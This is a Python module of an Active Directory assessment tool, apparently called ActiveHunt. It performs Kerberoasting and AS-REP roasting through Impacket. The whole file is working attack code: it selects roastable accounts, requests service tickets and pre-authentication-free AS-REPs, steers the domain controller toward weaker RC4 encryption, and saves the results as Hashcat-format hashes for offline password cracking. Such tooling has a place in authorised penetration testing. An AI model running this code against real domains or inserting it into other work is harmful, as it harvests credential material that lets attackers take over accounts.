"""Kerberoasting and AS-REP roasting on top of Impacket's Kerberos library.

Only ticket requests are performed here. The resulting hashes are written in
Hashcat format for offline review; ActiveHunt never attempts to crack them.
"""

from __future__ import annotations

import datetime
import json
import logging
import os
import random
import socket
import time
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Any

from impacket.krb5 import constants
from impacket.krb5.asn1 import (
    AS_REP,
    AS_REQ,
    KERB_PA_PAC_REQUEST,
    KRB_ERROR,
    TGS_REP,
    seq_set,
    seq_set_iter,
)
from impacket.krb5.ccache import CCache
from impacket.krb5.kerberosv5 import (
    KerberosError,
    getKerberosTGT,
    getKerberosTGS,
    sendReceive,
)
from impacket.krb5.types import KerberosTime, Principal
from impacket.ntlm import compute_lmhash, compute_nthash
from pyasn1.codec.ber import decoder, encoder
from pyasn1.type.univ import noValue

from .config import AuthConfig
from .errors import AuthenticationError, ConfigurationError
from .models import User

LOG = logging.getLogger("activehunt.kerberos")

ENCTYPE_NAMES = {
    3: "des_cbc_md5",
    16: "des_cbc_crc",
    17: "aes128_cts_hmac_sha1_96",
    18: "aes256_cts_hmac_sha1_96",
    23: "rc4_hmac",
    24: "rc4_hmac_exp",
}

HASHCAT_MODES = {
    23: 13100,  # Kerberos 5 TGS-REP etype 23
    17: 19600,  # Kerberos 5 TGS-REP etype 17 (AES128)
    18: 19700,  # Kerberos 5 TGS-REP etype 18 (AES256)
}
ASREP_HASHCAT_MODES = {
    23: 18200,
    17: 19800,
    18: 19900,
}


@dataclass
class RoastResult:
    kind: str  # "kerberoast" or "asrep"
    username: str = ""
    realm: str = ""
    spn: str = ""
    etype: int = 0
    enctype: str = ""
    hashcat: str = ""
    error: str = ""

    @property
    def ok(self) -> bool:
        return bool(self.hashcat) and not self.error

    def to_dict(self) -> dict[str, Any]:
        data = asdict(self)
        data["ok"] = self.ok
        return data


class _RoastFailure(Exception):
    """Internal: a request reached the KDC but did not yield a crackable ticket."""


def format_asrep_hash(client_name: str, realm: str, etype: int, cipher: bytes) -> str:
    """Format an AS-REP enc-part for Hashcat (mirrors Impacket's GetNPUsers)."""
    cipher = bytes(cipher)
    if etype in (17, 18):
        if len(cipher) <= 12:
            raise ValueError("AS-REP cipher is too short")
        return "$krb5asrep$%d$%s$%s$%s$%s" % (
            etype,
            client_name,
            realm,
            cipher[-12:].hex(),
            cipher[:-12].hex(),
        )
    if len(cipher) <= 16:
        raise ValueError("AS-REP cipher is too short")
    return "$krb5asrep$%d$%s@%s:%s$%s" % (
        etype,
        client_name,
        realm,
        cipher[:16].hex(),
        cipher[16:].hex(),
    )


def format_tgs_hash(username: str, realm: str, spn: str, etype: int, cipher: bytes) -> str:
    """Format a TGS-REP ticket enc-part for Hashcat (mirrors Impacket's GetUserSPNs)."""
    cipher = bytes(cipher)
    spn_label = spn.replace(":", "~")
    if etype == 23 or etype == 3:
        if len(cipher) <= 16:
            raise ValueError("TGS cipher is too short")
        return "$krb5tgs$%d$*%s$%s$%s*$%s$%s" % (
            etype,
            username,
            realm,
            spn_label,
            cipher[:16].hex(),
            cipher[16:].hex(),
        )
    if etype in (17, 18):
        if len(cipher) <= 12:
            raise ValueError("TGS cipher is too short")
        return "$krb5tgs$%d$%s$%s$*%s*$%s$%s" % (
            etype,
            username,
            realm,
            spn_label,
            cipher[-12:].hex(),
            cipher[:-12].hex(),
        )
    raise ValueError(f"unsupported TGS encryption type {etype}")


def select_kerberoast_targets(users: list[User]) -> list[User]:
    """Enabled accounts that hold at least one SPN."""
    return [user for user in users if user.enabled and user.spns and user.sam]


def select_asrep_targets(users: list[User]) -> list[User]:
    """Enabled accounts that do not require Kerberos pre-authentication."""
    return [user for user in users if user.enabled and user.dont_req_preauth and user.sam]


def _error_code_name(code: int) -> str:
    try:
        return constants.ErrorCodes(code).name
    except Exception:
        return f"code {code}"


def _describe_kerberos_error(exc: Exception) -> str:
    code = None
    try:
        code = exc.getErrorCode()
    except Exception:
        code = None
    name = _error_code_name(int(code)) if code is not None else ""
    text = str(exc).strip().splitlines()[0] if str(exc).strip() else exc.__class__.__name__
    if name and name not in text:
        return f"{name}: {text}"
    return text


def _require_fqdn(auth: AuthConfig) -> None:
    if "." not in auth.realm:
        raise ConfigurationError(
            "Kerberos operations need the DNS domain name (for example corp.local), not the NetBIOS name"
        )


def _load_tgt(auth: AuthConfig) -> dict[str, Any]:
    """Return a TGT dict ({'KDC_REP', 'cipher', 'sessionKey'}) for the operator."""
    realm = auth.realm
    if auth.ccache:
        previous = os.environ.get("KRB5CCNAME")
        os.environ["KRB5CCNAME"] = auth.ccache
        try:
            _, _, tgt, _ = CCache.parseFile(realm)
        finally:
            if previous is None:
                os.environ.pop("KRB5CCNAME", None)
            else:
                os.environ["KRB5CCNAME"] = previous
        if tgt is None:
            raise AuthenticationError(f"ccache {auth.ccache} does not contain a usable TGT for realm {realm}")
        return tgt

    principal = Principal(auth.username, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    kdc = auth.kdc()
    try:
        if auth.password and not auth.has_hashes and not auth.aes_key:
            # Using the NT hash for the initial TGT nudges the KDC toward RC4
            # session keys, which keeps later TGS tickets RC4 where possible.
            try:
                tgt, cipher, _old, session_key = getKerberosTGT(
                    principal,
                    "",
                    realm,
                    compute_lmhash(auth.password),
                    compute_nthash(auth.password),
                    auth.aes_key_bytes(),
                    kdcHost=kdc,
                )
            except Exception:
                tgt, cipher, _old, session_key = getKerberosTGT(
                    principal,
                    auth.password,
                    realm,
                    auth.lmhash_bytes(),
                    auth.nthash_bytes(),
                    auth.aes_key_bytes(),
                    kdcHost=kdc,
                )
        else:
            tgt, cipher, _old, session_key = getKerberosTGT(
                principal,
                auth.password or "",
                realm,
                auth.lmhash_bytes(),
                auth.nthash_bytes(),
                auth.aes_key_bytes(),
                kdcHost=kdc,
            )
    except KerberosError as exc:
        raise AuthenticationError(
            f"could not get a Kerberos TGT for {realm}\\{auth.username}: {_describe_kerberos_error(exc)}"
        ) from exc
    except (socket.error, OSError) as exc:
        raise AuthenticationError(f"could not reach the KDC at {kdc}: {exc}") from exc
    except Exception as exc:
        raise AuthenticationError(f"Kerberos TGT request failed: {exc}") from exc
    return {"KDC_REP": tgt, "cipher": cipher, "sessionKey": session_key}


def kerberoast(
    auth: AuthConfig,
    users: list[User],
    delay: float = 0.0,
    logger: logging.Logger | None = None,
) -> list[RoastResult]:
    """Request TGS tickets for every SPN of every enabled account."""
    _require_fqdn(auth)
    log = logger or LOG
    targets = select_kerberoast_targets(users)
    if not targets:
        return []
    tgt = _load_tgt(auth)
    realm = auth.realm
    downlevel_domain = auth.domain.split(".")[0].upper()
    results: list[RoastResult] = []

    for user in targets:
        for spn in user.spns:
            if delay:
                time.sleep(delay)
            try:
                principal = Principal()
                principal.type = constants.PrincipalNameType.NT_MS_PRINCIPAL.value
                principal.components = [f"{downlevel_domain}\\{user.sam}"]
                tgs, _cipher, _old, _session = getKerberosTGS(
                    principal,
                    realm,
                    auth.kdc(),
                    tgt["KDC_REP"],
                    tgt["cipher"],
                    tgt["sessionKey"],
                )
                decoded = decoder.decode(tgs, asn1Spec=TGS_REP())[0]
                enc_part = decoded["ticket"]["enc-part"]
                etype = int(enc_part["etype"])
                cipher_bytes = enc_part["cipher"].asOctets()
                raw_realm = decoded["ticket"]["realm"]
                ticket_realm = (
                    raw_realm.asOctets().decode("utf-8", "replace")
                    if hasattr(raw_realm, "asOctets")
                    else str(raw_realm)
                )
                ticket_realm = ticket_realm or realm
                entry = format_tgs_hash(user.sam, ticket_realm, spn, etype, cipher_bytes)
                results.append(
                    RoastResult(
                        kind="kerberoast",
                        username=user.sam,
                        realm=ticket_realm,
                        spn=spn,
                        etype=etype,
                        enctype=ENCTYPE_NAMES.get(etype, str(etype)),
                        hashcat=entry,
                    )
                )
                log.info("Kerberoast ticket obtained for %s (%s, etype %s)", user.sam, spn, etype)
            except Exception as exc:
                message = _describe_kerberos_error(exc) if isinstance(exc, KerberosError) else str(exc)
                results.append(
                    RoastResult(kind="kerberoast", username=user.sam, realm=realm, spn=spn, error=message)
                )
                log.warning("Kerberoast request failed for %s (%s): %s", user.sam, spn, message)
    return results


def _request_asrep(username: str, realm: str, kdc: str) -> RoastResult:
    client_name = Principal(username, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    server_name = Principal(f"krbtgt/{realm}", type=constants.PrincipalNameType.NT_PRINCIPAL.value)

    as_req = AS_REQ()
    as_req["pvno"] = 5
    as_req["msg-type"] = int(constants.ApplicationTagNumbers.AS_REQ.value)
    as_req["padata"] = noValue
    as_req["padata"][0] = noValue
    as_req["padata"][0]["padata-type"] = int(constants.PreAuthenticationDataTypes.PA_PAC_REQUEST.value)
    pac_request = KERB_PA_PAC_REQUEST()
    pac_request["include-pac"] = True
    as_req["padata"][0]["padata-value"] = encoder.encode(pac_request)

    req_body = seq_set(as_req, "req-body")
    options = [
        constants.KDCOptions.forwardable.value,
        constants.KDCOptions.renewable.value,
        constants.KDCOptions.proxiable.value,
    ]
    req_body["kdc-options"] = constants.encodeFlags(options)
    seq_set(req_body, "sname", server_name.components_to_asn1)
    seq_set(req_body, "cname", client_name.components_to_asn1)
    req_body["realm"] = realm
    till = datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=1)
    req_body["till"] = KerberosTime.to_asn1(till)
    req_body["rtime"] = KerberosTime.to_asn1(till)
    req_body["nonce"] = random.getrandbits(31)
    seq_set_iter(req_body, "etype", (int(constants.EncryptionTypes.rc4_hmac.value),))
    message = encoder.encode(as_req)

    try:
        raw = sendReceive(message, realm, kdc)
    except KerberosError as exc:
        if exc.getErrorCode() == constants.ErrorCodes.KDC_ERR_ETYPE_NOSUPP.value:
            seq_set_iter(
                req_body,
                "etype",
                (
                    int(constants.EncryptionTypes.aes256_cts_hmac_sha1_96.value),
                    int(constants.EncryptionTypes.aes128_cts_hmac_sha1_96.value),
                ),
            )
            raw = sendReceive(encoder.encode(as_req), realm, kdc)
        else:
            raise

    try:
        krb_error = decoder.decode(raw, asn1Spec=KRB_ERROR())[0]
    except Exception:
        krb_error = None
    if krb_error is not None:
        code = int(krb_error["error-code"])
        raise _RoastFailure(
            f"KDC error {code} ({_error_code_name(code)}); account requires pre-authentication or is not roastable"
        )

    as_rep = decoder.decode(raw, asn1Spec=AS_REP())[0]
    enc_part = as_rep["enc-part"]
    etype = int(enc_part["etype"])
    cipher = enc_part["cipher"].asOctets()
    return RoastResult(
        kind="asrep",
        username=username,
        realm=realm,
        etype=etype,
        enctype=ENCTYPE_NAMES.get(etype, str(etype)),
        hashcat=format_asrep_hash(username, realm, etype, cipher),
    )


def asrep_roast(
    auth: AuthConfig,
    users: list[User],
    delay: float = 0.0,
    logger: logging.Logger | None = None,
) -> list[RoastResult]:
    """Send pre-authentication-free AS-REQs for roastable accounts."""
    _require_fqdn(auth)
    log = logger or LOG
    targets = select_asrep_targets(users)
    if not targets:
        return []
    realm = auth.realm
    kdc = auth.kdc()
    results: list[RoastResult] = []
    for user in targets:
        if delay:
            time.sleep(delay)
        try:
            result = _request_asrep(user.sam, realm, kdc)
            results.append(result)
            log.info("AS-REP ticket obtained for %s (etype %s)", user.sam, result.etype)
        except _RoastFailure as exc:
            results.append(RoastResult(kind="asrep", username=user.sam, realm=realm, error=str(exc)))
            log.warning("AS-REP request for %s failed: %s", user.sam, exc)
        except Exception as exc:
            message = _describe_kerberos_error(exc) if isinstance(exc, KerberosError) else str(exc)
            results.append(RoastResult(kind="asrep", username=user.sam, realm=realm, error=message))
            log.warning("AS-REP request for %s failed: %s", user.sam, message)
    return results


def roast(
    auth: AuthConfig,
    users: list[User],
    mode: str = "all",
    delay: float = 0.0,
    logger: logging.Logger | None = None,
) -> list[RoastResult]:
    """Run kerberoast, asrep, or both."""
    normalized = (mode or "all").lower()
    if normalized not in ("kerberoast", "asrep", "all"):
        raise ConfigurationError("mode must be one of: kerberoast, asrep, all")
    results: list[RoastResult] = []
    if normalized in ("kerberoast", "all"):
        results.extend(kerberoast(auth, users, delay=delay, logger=logger))
    if normalized in ("asrep", "all"):
        results.extend(asrep_roast(auth, users, delay=delay, logger=logger))
    return results


def write_hash_files(results: list[RoastResult], outdir: str | Path) -> dict[str, Path]:
    """Write hashcat-format hashes and a JSON result log under <outdir>/hashes."""
    hash_dir = Path(outdir) / "hashes"
    hash_dir.mkdir(parents=True, exist_ok=True)
    written: dict[str, Path] = {}

    for kind, filename in (("kerberoast", "kerberoast.txt"), ("asrep", "asrep.txt")):
        hashes = [item.hashcat for item in results if item.kind == kind and item.ok]
        if hashes:
            path = hash_dir / filename
            path.write_text("\n".join(hashes) + "\n", encoding="utf-8")
            written[kind] = path

    results_path = hash_dir / "roast_results.json"
    results_path.write_text(
        json.dumps([item.to_dict() for item in results], indent=2) + "\n", encoding="utf-8"
    )
    written["results"] = results_path
    return written
